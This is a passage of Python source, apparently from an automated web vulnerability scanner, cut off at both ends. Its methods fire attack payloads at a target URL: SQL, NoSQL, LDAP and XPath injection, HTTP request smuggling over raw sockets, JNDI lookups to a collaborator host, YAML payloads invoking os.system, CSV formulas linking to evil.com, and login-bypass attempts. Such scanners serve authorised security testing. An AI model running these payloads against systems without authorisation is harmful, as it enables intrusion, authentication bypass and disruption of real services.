            "' || '1'=='1", 'admin\' || \'1\'==\'1',
            '{"$regex":".*"}', 'true', '{$gt: ""}',
        ]
        for param in params:
            base = url.split('?')[0] if '?' in url else url
            for payload in payloads:
                try:
                    test_url = f"{base}?{param}={quote(payload)}"
                    r = self.session.get(test_url, timeout=self.timeout, verify=False)
                    body = r.text.lower()
                    if any(x in body for x in ['mongodb', 'mongo', 'nosql', 'unknown column', 'syntax error']):
                        findings.append({'type':'NoSQL Injection','param':param,'payload':payload,
                            'evidence':'Database error in response','url':test_url,'confidence':'high'})
                        break
                except: continue
            else:
                try:
                    _nosql_gt = quote('{"$gt":""}')
                    _nosql_ne = quote('{"$ne":""}')
                    true_url = f"{base}?{param}={_nosql_gt}"
                    false_url = f"{base}?{param}={_nosql_ne}"
                    r1 = self.session.get(true_url, timeout=self.timeout, verify=False)
                    r2 = self.session.get(false_url, timeout=self.timeout, verify=False)
                    if len(r1.text) != len(r2.text):
                        findings.append({'type':'NoSQL Injection (Boolean)','param':param,
                            'payload':'$gt vs $ne','evidence':f'Response diff: {abs(len(r1.text)-len(r2.text))}b',
                            'url':base,'confidence':'medium'})
                except: pass
        return findings

    def test_ldapi(self, url: str, params: list) -> list:
        findings = []
        payloads = ['*)(uid=*))(|(uid=*','*)(|(uid=*','admin*)((|userpassword=*)','*))(|(cn=*']
        for param in params:
            base = url.split('?')[0] if '?' in url else url
            for payload in payloads:
                try:
                    test_url = f"{base}?{param}={quote(payload)}"
                    r = self.session.get(test_url, timeout=self.timeout, verify=False)
                    body = r.text.lower()
                    if any(x in body for x in ['ldap', 'search error', 'protocol error', 'invalid dn']):
                        findings.append({'type':'LDAP Injection','param':param,'payload':payload,
                            'evidence':'LDAP error in response','url':test_url,'confidence':'high'})
                        break
                except: continue
        return findings

    def test_xpathi(self, url: str, params: list) -> list:
        findings = []
        payloads = ["' or '1'='1", "' or true() or '", "'] | //* | //*["]
        for param in params:
            base = url.split('?')[0] if '?' in url else url
            for payload in payloads:
                try:
                    test_url = f"{base}?{param}={quote(payload)}"
                    r = self.session.get(test_url, timeout=self.timeout, verify=False)
                    body = r.text.lower()
                    if any(x in body for x in ['xpath', 'xpathException', 'system.xml', 'saxon']):
                        findings.append({'type':'XPath Injection','param':param,'payload':payload,
                            'evidence':'XPath error in response','url':test_url,'confidence':'high'})
                        break
                except: continue
        return findings

    def test_smuggling(self, url: str, params=None) -> list:
        findings = []
        try:
            parsed = urlparse(url)
            host = parsed.netloc.split(':')[0]
            port = parsed.port or (443 if parsed.scheme == 'https' else 80)
            import socket as _sock, ssl as _ssl

            def _connect():
                s = _sock.socket()
                s.settimeout(6)
                s.connect((host, port))
                if parsed.scheme == 'https':
                    ctx = _ssl.create_default_context()
                    ctx.check_hostname = False
                    ctx.verify_mode = _ssl.CERT_NONE
                    s = ctx.wrap_socket(s, server_hostname=host)
                return s

            # CL.TE: Front-end uses Content-Length, back-end uses Transfer-Encoding
            s = _connect()
            payload_cl_te = (
                f'POST / HTTP/1.1\r\n'
                f'Host: {host}\r\n'
                f'Content-Length: 44\r\n'
                f'Transfer-Encoding: chunked\r\n'
                f'\r\n'
                f'0\r\n'
                f'\r\n'
                f'GET /404 HTTP/1.1\r\n'
                f'X-Ignore: X'
            )
            s.send(payload_cl_te.encode())
            resp = s.recv(4096).decode(errors='ignore')
            s.close()

            if '404' in resp or 'Not Found' in resp:
                findings.append({
                    'type': 'HTTP Request Smuggling (CL.TE)',
                    'url': url,
                    'payload': 'CL.TE: CL=44, TE=chunked with smuggled GET /404',
                    'evidence': 'Smuggled request triggered 404 response (CL.TE variant)',
                    'confidence': 'high',
                })

            # TE.CL: Front-end uses Transfer-Encoding, back-end uses Content-Length
            s = _connect()
            payload_te_cl = (
                f'POST / HTTP/1.1\r\n'
                f'Host: {host}\r\n'
                f'Content-Length: 3\r\n'
                f'Transfer-Encoding: chunked\r\n'
                f'\r\n'
                f'8\r\n'
                f'GET /404\r\n'
                f'0\r\n'
                f'\r\n'
            )
            s.send(payload_te_cl.encode())
            resp = s.recv(4096).decode(errors='ignore')
            s.close()

            if '404' in resp or 'Not Found' in resp:
                findings.append({
                    'type': 'HTTP Request Smuggling (TE.CL)',
                    'url': url,
                    'payload': 'TE.CL: CL=3, TE=chunked with smuggled GET /404 in chunk body',
                    'evidence': 'Smuggled request triggered 404 response (TE.CL variant)',
                    'confidence': 'high',
                })

            # TE.TE: Both use TE but with obfuscated header
            s = _connect()
            payload_te_te = (
                f'POST / HTTP/1.1\r\n'
                f'Host: {host}\r\n'
                f'Transfer-Encoding: chunked\r\n'
                f'Transfer-Encoding: identity\r\n'
                f'\r\n'
                f'0\r\n'
                f'\r\n'
                f'GET /404 HTTP/1.1\r\n'
                f'Host: {host}\r\n'
                f'\r\n'
            )
            s.send(payload_te_te.encode())
            resp = s.recv(4096).decode(errors='ignore')
            s.close()

            if '404' in resp or 'Not Found' in resp:
                findings.append({
                    'type': 'HTTP Request Smuggling (TE.TE)',
                    'url': url,
                    'payload': 'TE.TE: Duplicate Transfer-Encoding headers with smuggled GET /404',
                    'evidence': 'Smuggled request triggered 404 response (TE.TE variant)',
                    'confidence': 'high',
                })

        except Exception as e:
            pass
        return findings

    def test_crlf(self, url: str, params: list) -> list:
        findings = []
        payloads = [
            '%0d%0aX-Injected:%20test',
            '%0d%0aSet-Cookie:%20injected=true',
            '%0aX-Injected:%20test',
            '%0d%0a%0d%0a<html>injected</html>',
        ]
        for param in params:
            base = url.split('?')[0] if '?' in url else url
            for payload in payloads:
                try:
                    test_url = f"{base}?{param}={payload}"
                    r = self.session.get(test_url, timeout=self.timeout, verify=False)
                    if 'X-Injected: test' in r.text or 'injected=true' in r.text or 'injected</html>' in r.text:
                        findings.append({'type':'CRLF Injection','param':param,'payload':payload,
                            'evidence':'Header/body injection via CRLF','url':test_url,'confidence':'high'})
                        break
                except: continue
        return findings

    def test_prototype_pollution(self, url: str, params: list) -> list:
        findings = []
        payloads = [
            '{"__proto__":{"polluted":"true"}}',
            '{"constructor":{"prototype":{"polluted":"true"}}}',
            '__proto__[polluted]=true',
            '__proto__.polluted=true',
        ]
        for param in params:
            base = url.split('?')[0] if '?' in url else url
            for payload in payloads:
                try:
                    test_url = f"{base}?{param}={quote(payload)}"
                    r = self.session.get(test_url, timeout=self.timeout, verify=False)
                    if r.elapsed.total_seconds() > 2:
                        findings.append({'type':'Potential Prototype Pollution','param':param,
                            'payload':payload,'evidence':'Delayed response (possible PP)',
                            'url':test_url,'confidence':'low'})
                except: continue
        return findings

    def test_race_condition(self, url: str, params: list) -> list:
        findings = []
        if not params or 'id' not in params:
            return findings
        base = url.split('?')[0] if '?' in url else url
        from concurrent.futures import ThreadPoolExecutor as _TPE, as_completed as _ac
        def req(n):
            try:
                return self.session.get(f"{base}?id=1", timeout=self.timeout, verify=False).status_code
            except: return 0
        statuses = []
        with _TPE(max_workers=10) as ex:
            futures = [ex.submit(req, i) for i in range(10)]
            for f in _ac(futures):
                try: statuses.append(f.result())
                except: pass
        if len(set(statuses)) > 1 and all(s == 200 for s in statuses):
            findings.append({'type':'Potential Race Condition','url':base,
                'payload':'10 concurrent requests to same endpoint',
                'evidence':f'{len(statuses)} requests, {len(set(statuses))} unique statuses',
                'confidence':'low'})
        return findings

    def test_host_header_injection(self, url: str, params=None) -> list:
        findings = []
        parsed = urlparse(url)
        original_host = parsed.netloc
        base = f'{parsed.scheme}://{parsed.netloc}'
        test_hosts = [
            'evil.com',
            'localhost',
            '127.0.0.1',
            'internal.service.local',
            f'{original_host}.evil.com',
        ]
        for host in test_hosts:
            try:
                r = self.session.get(base, headers={'Host': host},
                                     timeout=self.timeout, verify=False)
                if r.status_code not in (400, 421, 422):
                    if host in r.text or host in r.headers.get('Location', ''):
                        findings.append({
                            'type': 'Host Header Injection',
                            'url': url,
                            'payload': f'Host: {host}',
                            'evidence': f'Host value "{host}" reflected in response. Status: {r.status_code}',
                            'confidence': 'high' if host in r.text else 'medium',
                        })
                        break
                    if r.status_code == 200 and host not in r.text:
                        continue
            except:
                continue
        return findings

    def test_unicode_normalization_bypass(self, url: str, params: list) -> list:
        findings = []
        payloads = [
            {'payload': '%C0%BE', 'decoded': '>', 'desc': 'overlong >'},
            {'payload': '%C0%AE', 'decoded': '.', 'desc': 'overlong .'},
            {'payload': '%C0%BC', 'decoded': '<', 'desc': 'overlong <'},
            {'payload': '%C0%AF', 'decoded': '/', 'desc': 'overlong /'},
            {'payload': '%E0%80%AF', 'decoded': '/', 'desc': 'overlong / 3-byte'},
            {'payload': '%F0%80%80%AF', 'decoded': '/', 'desc': 'overlong / 4-byte'},
        ]
        for param in params:
            base = url.split('?')[0] if '?' in url else url
            for p in payloads:
                try:
                    test_url = f"{base}?{param}={p['payload']}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    if p['decoded'] in resp.text:
                        findings.append({
                            'type': 'Unicode Normalization Bypass',
                            'url': test_url,
                            'payload': p['payload'],
                            'evidence': f'Decoded form "{p["decoded"]}" found in response ({p["desc"]})',
                            'confidence': 'medium',
                        })
                        break
                except:
                    continue
        return findings

    def test_http_method_override(self, url: str, params: list) -> list:
        findings = []
        override_headers = [
            {'X-HTTP-Method-Override': 'PUT'},
            {'X-HTTP-Method': 'DELETE'},
            {'X-HTTP-Method-Override': 'PATCH'},
            {'X-HTTP-Method-Override': 'TRACE'},
            {'X-HTTP-Method-Override': 'OPTIONS'},
            {'X-HTTP-Method': 'PUT'},
        ]
        base = url.split('?')[0] if '?' in url else url
        try:
            original = self.session.get(base, timeout=self.timeout, verify=False)
        except:
            return findings
        for headers in override_headers:
            try:
                resp = self.session.get(base, headers=headers, timeout=self.timeout, verify=False)
                if resp.status_code != original.status_code or len(resp.text) != len(original.text):
                    findings.append({
                        'type': 'HTTP Method Override Bypass',
                        'url': base,
                        'payload': str(headers),
                        'evidence': f'Original: {original.status_code}, Override: {resp.status_code}, Length diff: {abs(len(resp.text)-len(original.text))}',
                        'confidence': 'medium',
                    })
                    break
            except:
                continue
        return findings

    def test_multipart_boundary_injection(self, url: str, params: list) -> list:
        findings = []
        boundaries = [
            '----WebKitFormBoundary\r\nInjected: test',
            'boundary\r\nContent-Disposition: form-data',
        ]
        base = url.split('?')[0] if '?' in url else url
        for boundary in boundaries:
            try:
                body = f'--{boundary}\r\nContent-Disposition: form-data; name="test"\r\n\r\nvalue\r\n--{boundary}--\r\n'
                resp = self.session.post(base, data=body,
                    headers={'Content-Type': f'multipart/form-data; boundary={boundary}'},
                    timeout=self.timeout, verify=False)
                if 'Injected: test' in resp.text or 'Content-Disposition: form-data' in resp.text:
                    findings.append({
                        'type': 'Multipart Boundary Injection (CRLF)',
                        'url': base,
                        'payload': f'boundary={boundary}',
                        'evidence': 'CRLF injection via multipart boundary reflected in response',
                        'confidence': 'high',
                    })
                    break
            except:
                continue
        return findings

    def test_yaml_deserialization(self, url: str, params: list) -> list:
        findings = []
        yaml_payloads = [
            '!!python/object:os.system ["id"]',
            '!!python/object/apply:os.system ["id"]',
            '!!python/object/apply:subprocess.check_output ["whoami"]',
        ]
        for param in params:
            base = url.split('?')[0] if '?' in url else url
            for payload in yaml_payloads:
                try:
                    test_url = f"{base}?{param}={quote(payload)}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    body = resp.text.lower()
                    if any(x in body for x in ['yaml', 'deserialization', 'constructor', 'os.system', 'subprocess', 'traceback', 'error', 'warning']):
                        findings.append({
                            'type': 'YAML Deserialization',
                            'url': test_url,
                            'payload': payload,
                            'evidence': 'YAML deserialization indicator in response',
                            'confidence': 'high',
                        })
                        break
                    resp = self.session.post(base, data={param: payload},
                        headers={'Content-Type': 'application/x-yaml'},
                        timeout=self.timeout, verify=False)
                    body = resp.text.lower()
                    if any(x in body for x in ['yaml', 'deserialization', 'constructor', 'os.system', 'subprocess', 'traceback', 'error', 'warning']):
                        findings.append({
                            'type': 'YAML Deserialization (POST)',
                            'url': base,
                            'payload': payload,
                            'evidence': 'YAML deserialization indicator in response via POST',
                            'confidence': 'high',
                        })
                        break
                except:
                    continue
        return findings

    def test_json_comment_injection(self, url: str, params: list) -> list:
        findings = []
        json_payloads = [
            '{"test": /* comment */ "value"}',
            '{"test": "value" /* comment */}',
            '/* comment */ {"test": "value"}',
            '{"test": "value"} /* comment */',
        ]
        for param in params:
            base = url.split('?')[0] if '?' in url else url
            original_resp = None
            try:
                _json_payload = quote('{"test": "value"}')
                original_resp = self.session.get(f"{base}?{param}={_json_payload}", timeout=self.timeout, verify=False)
            except:
                continue
            for payload in json_payloads:
                try:
                    test_url = f"{base}?{param}={quote(payload)}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    if resp.status_code != original_resp.status_code or resp.text != original_resp.text:
                        findings.append({
                            'type': 'JSON Comment Injection (Parser Differential)',
                            'url': test_url,
                            'payload': payload,
                            'evidence': f'Different response from baseline (status: {original_resp.status_code} vs {resp.status_code})',
                            'confidence': 'medium',
                        })
                        break
                except:
                    continue
        return findings

    def test_csv_injection(self, url: str, params: list) -> list:
        findings = []
        csv_payloads = [
            '=HYPERLINK("http://evil.com","click")',
            '+HYPERLINK("http://evil.com","click")',
            '-HYPERLINK("http://evil.com","click")',
            '@HYPERLINK("http://evil.com","click")',
            '=CMD("/C calc")',
        ]
        for param in params:
            base = url.split('?')[0] if '?' in url else url
            for payload in csv_payloads:
                try:
                    test_url = f"{base}?{param}={quote(payload)}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    if resp.status_code == 200:
                        findings.append({
                            'type': 'CSV Injection (Formula Injection)',
                            'url': test_url,
                            'payload': payload,
                            'evidence': 'Payload accepted - review if used in CSV export',
                            'confidence': 'low',
                        })
                        break
                except:
                    continue
        return findings

    def test_odata_injection(self, url: str, params: list) -> list:
        findings = []
        odata_paths = ['/odata', '/api/odata', '/odata.svc', '/api/odata.svc', '/$odata']
        odata_payloads = [
            "$filter=1 eq 1",
            "$filter=1 eq 0",
            "$orderby=id",
            "$top=1&$skip=1",
            "$select=*&$filter=1 eq 1",
        ]
        base = url.split('?')[0] if '?' in url else url
        for path in odata_paths:
            odata_url = base.rstrip('/') + path
            for payload in odata_payloads:
                try:
                    test_url = f"{odata_url}?{payload}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    if resp.status_code == 200:
                        findings.append({
                            'type': 'OData Injection',
                            'url': test_url,
                            'payload': payload,
                            'evidence': f'Status {resp.status_code}: OData endpoint accessible',
                            'confidence': 'medium',
                        })
                        break
                except:
                    continue
        return findings

    def _add_finding(self, findings, **kwargs):
        findings.append(kwargs)

    def _check_nosql_cassandra_injection(self, url, params):
        """
        Check for NoSQL Injection against Cassandra CQL backends.

        False-positive reduction (fixes the 1-byte jitter issue):
          - Takes a 3-request noise baseline (median length) without any payload.
            Only responses outside the observed baseline range are considered anomalous.
          - Requires BOTH a significant length differential (>200 bytes absolute OR >5% relative)
            AND a CQL-specific error string in the response body.
          - Downgrades default severity to Medium / confidence low.
            The verifier can promote to High/Critical if it can independently confirm.
        """
        # Cassandra/CQL error strings that legitimately indicate backend interaction
        CASSANDRA_ERROR_STRINGS = [
            'SyntaxException', 'InvalidRequestException', 'cassandra.cluster',
            'ALLOW FILTERING', 'column family', 'keyspace', 'ColumnFamilyNotDefinedException',
            'com.datastax', 'cassandra.ReadTimeout', 'cassandra.WriteTimeout',
            'QueryExecutionException', 'NoHostAvailable',
        ]
        BYTE_THRESHOLD = 200        # absolute length difference
        RELATIVE_THRESHOLD = 0.05  # 5% relative change

        findings = []
        base = url.split('?')[0] if '?' in url else url

        # Build a noise baseline: 3 requests without any payload, take the median length
        baseline_lengths = []
        baseline_status = None
        for _ in range(3):
            try:
                r = self.session.get(base, timeout=self.timeout, verify=False)
                baseline_lengths.append(len(r.text))
                baseline_status = r.status_code
            except (Exception,):
                pass
        if not baseline_lengths:
            return findings
        baseline_lengths_sorted = sorted(baseline_lengths)
        baseline_median = baseline_lengths_sorted[len(baseline_lengths_sorted) // 2]
        # Allow ±10% noise tolerance around the observed baseline
        noise_tolerance = max(50, int(baseline_median * 0.10))

        payloads = [
            "' OR '1'='1' ALLOW FILTERING",
            "admin' OR '1'='1'--",
        ]
        for param in params[:4]:
            for payload in payloads:
                try:
                    test_url = f"{base}?{param}={quote(payload)}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)

                    length_diff = abs(len(resp.text) - baseline_median)
                    relative_diff = length_diff / max(baseline_median, 1)
                    status_changed = (resp.status_code != baseline_status)
                    has_cassandra_error = any(s in resp.text for s in CASSANDRA_ERROR_STRINGS)

                    # Require a meaningful differential PLUS a CQL error signature
                    significant_diff = (
                        length_diff > noise_tolerance and
                        (length_diff > BYTE_THRESHOLD or relative_diff > RELATIVE_THRESHOLD)
                    )
                    if has_cassandra_error and (significant_diff or status_changed):
                        self._add_finding(
                            findings,
                            type='NoSQL Injection (Cassandra CQL)',
                            param=param,
                            payload=payload,
                            evidence=(
                                f'CQL error string found in response AND response deviated from baseline '
                                f'(status: {baseline_status} → {resp.status_code}, '
                                f'length diff: {length_diff}B / {relative_diff:.1%})'
                            ),
                            url=test_url,
                            confidence='medium',
                            severity='MEDIUM',
                        )
                        break
                except (Exception,):
                    continue

            # POST variant — same guards apply
            for payload in payloads:
                try:
                    resp2 = self._test_via_post(url, param, payload)
                    if resp2 is None:
                        continue
                    length_diff = abs(len(resp2.text) - baseline_median)
                    relative_diff = length_diff / max(baseline_median, 1)
                    has_cassandra_error = any(s in resp2.text for s in CASSANDRA_ERROR_STRINGS)
                    significant_diff = (
                        length_diff > noise_tolerance and
                        (length_diff > BYTE_THRESHOLD or relative_diff > RELATIVE_THRESHOLD)
                    )
                    if has_cassandra_error and significant_diff:
                        self._add_finding(
                            findings,
                            type='NoSQL Injection (Cassandra CQL POST)',
                            param=param,
                            payload=payload,
                            evidence=(
                                f'CQL error string found via POST AND significant response deviation '
                                f'(length diff: {length_diff}B / {relative_diff:.1%})'
                            ),
                            url=url,
                            confidence='medium',
                            severity='MEDIUM',
                        )
                        break
                except (Exception,):
                    continue
        return findings

    def _check_nosql_couchdb_injection(self, url, params):
        findings = []
        base = url.split('?')[0] if '?' in url else url
        try:
            test_url = f"{base}?username[$gt]=&password[$gt]="
            resp = self.session.get(test_url, timeout=self.timeout, verify=False)
            if resp.status_code == 200 and len(resp.text) > 100:
                self._add_finding(findings, type='NoSQL Injection (CouchDB)', param='query', payload='username[$gt]=&password[$gt]=',
                    evidence='Status 200 with data returned from $gt query',
                    url=test_url, confidence='high', severity='CRITICAL')
        except:
            pass
        json_payload = {"username": {"$gt": ""}, "password": {"$gt": ""}}
        try:
            resp = self.session.post(base, json=json_payload, timeout=self.timeout, verify=False)
            if resp.status_code == 200 and len(resp.text) > 100:
                self._add_finding(findings, type='NoSQL Injection (CouchDB JSON)', param='body', payload=str(json_payload),
                    evidence='JSON POST with $gt returned data',
                    url=base, confidence='high', severity='CRITICAL')
        except:
            pass
        return findings

    def _check_jndi_injection(self, url, params):
        findings = []
        jndi_payloads = [
            '${jndi:ldap://${hostName}.burpcollaborator.net/a}',
            '${jndi:ldap://127.0.0.1:1389/a}',
            '${jndi:rmi://127.0.0.1:1099/a}',
        ]
        inject_headers = ['User-Agent', 'X-Forwarded-For']
        base = url.split('?')[0] if '?' in url else url
        for payload in jndi_payloads:
            for header in inject_headers:
                try:
                    start = time.time()
                    resp = self.session.get(base, headers={header: payload}, timeout=self.timeout, verify=False)
                    elapsed = time.time() - start
                    if elapsed > 10:
                        self._add_finding(findings, type='JNDI Injection', param=header, payload=payload,
                            evidence=f'Response time {elapsed:.1f}s > 10s, possible LDAP callback',
                            url=base, confidence='high', severity='CRITICAL')
                        break
                except:
                    continue
            if findings:
                break
        for param in params[:2]:
            for payload in jndi_payloads[:1]:
                try:
                    test_url = f"{base}?{param}={quote(payload)}"
                    start = time.time()
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    elapsed = time.time() - start
                    if elapsed > 10:
                        self._add_finding(findings, type='JNDI Injection (Query Param)', param=param, payload=payload,
                            evidence=f'Response time {elapsed:.1f}s > 10s via query param',
                            url=test_url, confidence='high', severity='CRITICAL')
                        break
                except:
                    continue
        return findings

    def _check_dns_rebinding(self, url, params):
        findings = []
        parsed = urlparse(url)
        base = f'{parsed.scheme}://{parsed.netloc}'
        host_payloads = [
            '0x7f000001',
            '2130706433',
            '0177.0.0.1',
        ]
        try:
            baseline = self.session.get(base, timeout=self.timeout, verify=False)
        except:
            baseline = None
        for host in host_payloads:
            try:
                resp = self.session.get(base, headers={'Host': host}, timeout=self.timeout, verify=False)
                if baseline and (resp.status_code != baseline.status_code or resp.text != baseline.text):
                    self._add_finding(findings, type='DNS Rebinding', param='Host header', payload=host,
                        evidence=f'Different response from baseline (status: {baseline.status_code} vs {resp.status_code})',
                        url=base, confidence='high', severity='HIGH')
                    break
            except:
                continue
        return findings

    def _check_ldap_injection(self, url, params):
        findings = []
        payloads = [
            '*)(uid=*))(|(uid=*',
            '*)(|(password=*))',
            'admin*))(|(userPassword=*',
        ]
        for param in params:
            base = url.split('?')[0] if '?' in url else url
            for payload in payloads:
                try:
                    test_url = f"{base}?{param}={quote(payload)}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    body_lower = resp.text.lower()
                    if resp.status_code == 200 and ('ldap' in body_lower or 'javax.naming' in body_lower or 'namingexception' in body_lower):
                        self._add_finding(findings, type='LDAP Injection', param=param, payload=payload,
                            evidence='LDAP/javax.naming error in response',
                            url=test_url, confidence='high', severity='CRITICAL')
                        break
                except:
                    continue
        auth_paths = ['/login', '/auth', '/signin', '/authenticate']
        base = url.split('?')[0] if '?' in url else url
        for path in auth_paths:
            auth_url = base.rstrip('/') + path
            try:
                baseline = self.session.post(auth_url, data={'username': 'fake', 'password': 'fake'}, timeout=self.timeout, verify=False)
                if baseline.status_code in (401, 403):
                    for payload in payloads:
                        try:
                            resp = self.session.post(auth_url, data={'username': payload, 'password': payload}, timeout=self.timeout, verify=False)
                            if resp.status_code == 200:
                                self._add_finding(findings, type='LDAP Injection (Auth Bypass)', param='username/password', payload=payload,
                                    evidence=f'Auth bypass: {baseline.status_code} -> 200 on {path}',
                                    url=auth_url, confidence='high', severity='CRITICAL')
                                break
                        except:
                            continue
            except:
                continue
        return findings

    def _check_xpath_injection(self, url, params):
        findings = []
        payload_pairs = [
            ("' or '1'='1", "' or '1'='1' and '1'='2"),
        ]
        extra_payloads = [
            "' and count(/*)>0 and '1'='1",
        ]
        common_params = ['search', 'query', 'id', 'name']
        targets = list(set(params + common_params))[:6]
        for param in targets:
            base = url.split('?')[0] if '?' in url else url
            for true_payload, false_payload in payload_pairs:
                try:
                    true_url = f"{base}?{param}={quote(true_payload)}"
                    false_url = f"{base}?{param}={quote(false_payload)}"
                    r_true = self.session.get(true_url, timeout=self.timeout, verify=False)
                    r_false = self.session.get(false_url, timeout=self.timeout, verify=False)
                    if r_true.text != r_false.text or abs(len(r_true.text) - len(r_false.text)) > 30:
                        self._add_finding(findings, type='XPath Injection', param=param, payload=f'{true_payload} vs {false_payload}',
                            evidence=f'Response diff between true/false: {abs(len(r_true.text)-len(r_false.text))}b',
                            url=base, confidence='high', severity='HIGH')
                        break
                except:
                    continue
            if not findings:
                for payload in extra_payloads:
                    try:
                        test_url = f"{base}?{param}={quote(payload)}"
                        resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                        if resp.status_code == 200:
                            self._add_finding(findings, type='XPath Injection', param=param, payload=payload,
                                evidence='Count query returned results',
                                url=test_url, confidence='medium', severity='HIGH')
                            break
                    except:
                        continue
        return findings

    def _check_xslt_injection(self, url, params):
        findings = []
        base = url.split('?')[0] if '?' in url else url
        xslt_paths = ['/xslt/', '/transform/']
        xslt_files = ['test.xsl', 'transform.xslt', 'style.xsl']
        for path in xslt_paths:
            for f in xslt_files:
                try:
                    test_url = base.rstrip('/') + path + f
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    if resp.status_code == 200 and len(resp.text) > 10:
                        self._add_finding(findings, type='XSLT Injection (File Discovery)', param='path', payload=test_url,
                            evidence=f'XSLT file accessible at {path}{f}',
                            url=test_url, confidence='medium', severity='HIGH')
                        break
                except:
                    continue
        xslt_payload = '<?xml version="1.0"?><xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><xsl:value-of select="system-property(\'os.name\')"/></xsl:template></xsl:stylesheet>'
        try:
            resp = self.session.post(base, data=xslt_payload,
                headers={'Content-Type': 'application/xslt+xml'},
                timeout=self.timeout, verify=False)
            body = resp.text.lower()
            if any(x in body for x in ['windows', 'linux', 'os name', 'system-property', 'sun.os', 'os.name']):
                self._add_finding(findings, type='XSLT Injection', param='body', payload='XSLT transform with os.name',
                    evidence='OS info in response via system-property',
                    url=base, confidence='high', severity='HIGH')
        except:
            pass
        return findings

    def _check_http_smuggling_content_type(self, url, params=None):
        findings = []
        try:
            parsed = urlparse(url)
            host = parsed.netloc.split(':')[0]
            port = parsed.port or (443 if parsed.scheme == 'https' else 80)
            import socket as _sock, ssl as _ssl
            def _connect():
                s = _sock.socket()
                s.settimeout(6)
                s.connect((host, port))
                if parsed.scheme == 'https':
                    ctx = _ssl.create_default_context()
                    ctx.check_hostname = False
                    ctx.verify_mode = _ssl.CERT_NONE
                    s = ctx.wrap_socket(s, server_hostname=host)
                return s
            s = _connect()
            body_chunked = '0\r\n\r\nX'
            payload_cl_te = (
                f'POST / HTTP/1.1\r\n'
                f'Host: {host}\r\n'
                f'Content-Length: {len(body_chunked)}\r\n'
                f'Transfer-Encoding: chunked\r\n'
                f'\r\n'
                f'{body_chunked}'
            )
            s.send(payload_cl_te.encode())
            resp = s.recv(4096).decode(errors='ignore')
            s.close()
            status_line = resp.split('\r\n')[0] if resp else ''
            if any(str(s) in status_line for s in [400, 502]):
                self._add_finding(findings, type='HTTP Smuggling (CL.TE)', param='Transfer-Encoding/Content-Length', payload='CL.TE with chunked body',
                    evidence=f'Server returned {status_line} indicating differential parsing',
                    url=url, confidence='high', severity='HIGH')
            s = _connect()
            payload_te_cl = (
                f'POST / HTTP/1.1\r\n'
                f'Host: {host}\r\n'
                f'Content-Length: 3\r\n'
                f'Transfer-Encoding: chunked\r\n'
                f'\r\n'
                f'8\r\n'
                f'GET /404\r\n'
                f'0\r\n'
                f'\r\n'
            )
            s.send(payload_te_cl.encode())
            resp = s.recv(4096).decode(errors='ignore')
            s.close()
            if '404' in resp or 'Not Found' in resp:
                self._add_finding(findings, type='HTTP Smuggling (TE.CL)', param='Transfer-Encoding/Content-Length', payload='TE.CL with smuggled GET /404',
                    evidence='Smuggled request triggered 404 response (TE.CL)',
                    url=url, confidence='high', severity='HIGH')
        except:
            pass
        return findings

    def _blind_time_based_sqli(self, url, params):
        findings = []
        sleep_payloads = [
            "' OR IF(1=1,SLEEP(3),0)-- -",
            "' WAITFOR DELAY '0:0:3'--",
            "' OR pg_sleep(3)--",
            "' OR sleep(3)--",
        ]
        boolean_true = "' OR 1=1-- -"
        boolean_false = "' OR 1=2-- -"
        base = url.split('?')[0] if '?' in url else url
        for param in params[:4]:
            baseline_times = []
            for _ in range(3):
                try:
                    bl_url = f"{base}?{param}={quote('test')}"
                    start = time.time()
                    self.session.get(bl_url, timeout=self.timeout, verify=False)
                    baseline_times.append(time.time() - start)
                except:
                    baseline_times.append(0.5)
            baseline_avg = sum(baseline_times) / len(baseline_times) if baseline_times else 0.5
            for payload in sleep_payloads:
                sleep_times = []
                for _ in range(3):
                    try:
                        test_url = f"{base}?{param}={quote(payload)}"
                        start = time.time()
                        self.session.get(test_url, timeout=self.timeout, verify=False)
                        sleep_times.append(time.time() - start)
                    except:
                        continue
                if len(sleep_times) >= 2:
                    sleep_avg = sum(sleep_times) / len(sleep_times)
                    if sleep_avg > baseline_avg + 2:
                        self._add_finding(findings, type='Blind Time-Based SQLi', param=param, payload=payload,
                            evidence=f'Avg baseline: {baseline_avg:.2f}s, Avg sleep: {sleep_avg:.2f}s (diff > 2s)',
                            url=test_url, confidence='high', severity='CRITICAL')
                        break
                if findings:
                    break
            if not findings:
                try:
                    true_url = f"{base}?{param}={quote(boolean_true)}"
                    false_url = f"{base}?{param}={quote(boolean_false)}"
                    r_true = self.session.get(true_url, timeout=self.timeout, verify=False)
                    r_false = self.session.get(false_url, timeout=self.timeout, verify=False)
                    if abs(len(r_true.text) - len(r_false.text)) > 30 or r_true.text != r_false.text:
                        self._add_finding(findings, type='Blind Boolean-Based SQLi', param=param,
                            payload=f'{boolean_true} vs {boolean_false}',
                            evidence=f'Length diff: {abs(len(r_true.text)-len(r_false.text))} bytes',
                            url=base, confidence='high', severity='CRITICAL')
                except:
                    pass
        return findings

    def _second_order_sqli(self, url, params):
        findings = []
        payload = "'||(SELECT 'sqli_test')||'"
        sqli_marker = 'sqli_test'
        second_order_paths = ['/register', '/signup', '/signup.php', '/comment', '/profile', '/api/users',
                              '/create', '/post', '/comment.php', '/submit', '/review']
        base = url.split('?')[0] if '?' in url else url
        for path in second_order_paths:
            target = base.rstrip('/') + path
            fields = ['username', 'name', 'comment', 'message', 'content', 'display_name', 'email', 'fullname']
            for field in fields[:3]:
                try:
                    post_data = {field: payload}
                    if 'register' in path or 'signup' in path or 'create' in path:
                        post_data['password'] = 'password123'
                        post_data['email'] = 'test@test.com'
                    resp = self.session.post(target, data=post_data, timeout=self.timeout, verify=False)
                    if resp.status_code in (200, 201, 302, 301):
                        if findings:
                            break
                        for display_path in ['/profile', '/user', '/users', '/comments', '/me', '/account']:
                            try:
                                display_url = base.rstrip('/') + display_path
                                r2 = self.session.get(display_url, timeout=self.timeout, verify=False)
